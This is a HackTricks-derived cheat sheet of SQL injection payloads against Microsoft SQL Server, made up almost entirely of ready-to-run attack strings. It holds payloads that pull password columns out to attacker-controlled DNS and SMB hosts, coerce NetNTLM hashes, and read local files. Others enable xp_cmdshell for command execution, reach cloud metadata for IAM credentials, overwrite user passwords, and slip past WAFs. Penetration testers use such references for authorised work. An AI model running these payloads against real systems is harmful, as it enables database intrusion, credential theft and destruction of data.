# MSSQL (Microsoft SQL Server) SQL Injection. Source: HackTricks. High-value: SQLi -> SSRF (metadata),
# NetNTLM theft, and RCE (xp_cmdshell / CLR). Check perms with fn_my_permissions before each primitive.

## Active Directory enumeration (via SQLi)
```
SELECT DEFAULT_DOMAIN();                                   # current domain
master.dbo.fn_varbintohexstr(SUSER_SID('DOMAIN\Administrator'))   # SID (last 4 bytes = RID; 500=admin)
SUSER_SNAME(0x0105...<sid+RID>)                            # RID -> username; brute RIDs 1000..2000 for all users
```

## Alternative error-based (WAF bypass) — type-conversion error leaks data
Concat with `%2b` into a function that errors on a string, surfacing the value:
```
?id=1'%2buser_name(@@version)--
```
Functions: `USER_NAME()  SUSER_NAME()  DB_NAME()  FILE_NAME()  TYPE_NAME()  COL_NAME()  PERMISSIONS()`

## Quick full dump (single query) — FOR JSON
```
-1'+union+select+null,concat_ws(0x3a,table_schema,table_name,column_name),null+from+information_schema.columns+for+json+auto--
# error-based variant (needs an alias):
1'+and+1=(select+concat_ws(0x3a,table_schema,table_name,column_name)a+from+information_schema.columns+for+json+auto)--
```
Current running query (needs VIEW SERVER STATE): `select text from sys.dm_exec_requests cross apply sys.dm_exec_sql_text(sql_handle)`.

## SSRF / file-read / NetNTLM coercion (UNC -> attacker OAST/SMB)
Each needs a permission — check first:
`SELECT * FROM fn_my_permissions(NULL,'SERVER');`
```
# fn_xe_file_target_read_file  (VIEW SERVER STATE / 2022+: VIEW SERVER PERFORMANCE STATE)
1+and+exists(select+*+from+fn_xe_file_target_read_file('C:\*.xel','\\'%2b(select+pass+from+users+where+id=1)%2b'.<OAST>\1.xem',null,null))
# fn_get_audit_file  (CONTROL SERVER / 2022+: VIEW SERVER SECURITY AUDIT)
1%2b(select+1+where+exists(select+*+from+fn_get_audit_file('\\'%2b(select+pass...)%2b'.<OAST>\',default,default)))
# fn_trace_gettable (CONTROL SERVER)
1+and+exists(select+*+from+fn_trace_gettable('\\'%2b(select+pass...)%2b'.<OAST>\1.trc',default))
# xp_dirtree / xp_fileexist / xp_subdirs  (SMB, port 445 only):
EXEC('master..xp_dirtree "\\'+@user+'.attacker\aa"');
# OPENROWSET(BULK) / BULK INSERT (ADMINISTER BULK OPERATIONS): read local file OR coerce SMB
SELECT * FROM OPENROWSET(BULK N'C:/Windows/win.ini', SINGLE_CLOB) AS x;
1+and+1=(select+x+from+OpenRowset(BULK+'C:/Windows/win.ini',SINGLE_CLOB)+R(x))--
BULK INSERT #t FROM '\\attacker\share\file';
# DMFs (if xp_* revoked): sys.dm_os_enumerate_filesystem('\\attacker\share','*'), sys.dm_os_file_exists('\\attacker\share\file')
```
UNC access runs as the SQL Server service account → leak/relay its NetNTLM. (Azure SQL uses blob/URI
sources, not UNC.)

## RCE
- **`xp_cmdshell`** — OS command exec (enable via `sp_configure` if dbo/sa; see WAF-bypass exec tricks).
- **CLR UDF (SQLHttp)** — needs dbo/sa: `sp_add_trusted_assembly <sha512>` → `CREATE ASSEMBLY` → a
  `WebClient.DownloadString(url)` UDF → **SSRF to cloud metadata**:
  `SET @url='http://169.254.169.254/latest/meta-data/iam/security-credentials/<role>/'; SELECT dbo.http(@url);`

## WAF bypasses (MSSQL-specific)
```
# non-standard whitespace:
?id=1%C2%85union%C2%85select%C2%A0null,@@version,null--
# 0e / 0x notation to obfuscate UNION:
?id=0eunion+select+null,@@version,null--        ?id=0xunion+select+null,@@version,null--
# period instead of space before column; \N separator:
?id=1+union+select+null,@@version,null+from.users--        ?id=0xunion+select\Nnull,@@version,null+from+users--
# stacked WITHOUT ';' (SELECT 'a' SELECT 'b'), and exec() smuggling:
admina'union select 1,'admin','testtest123'exec('select 1')--
admin'exec('update[users]set[password]=''a''')--
admin'exec('sp_configure''show advanced options'',''1''reconfigure')exec('sp_configure''xp_cmdshell'',''1''reconfigure')--
```
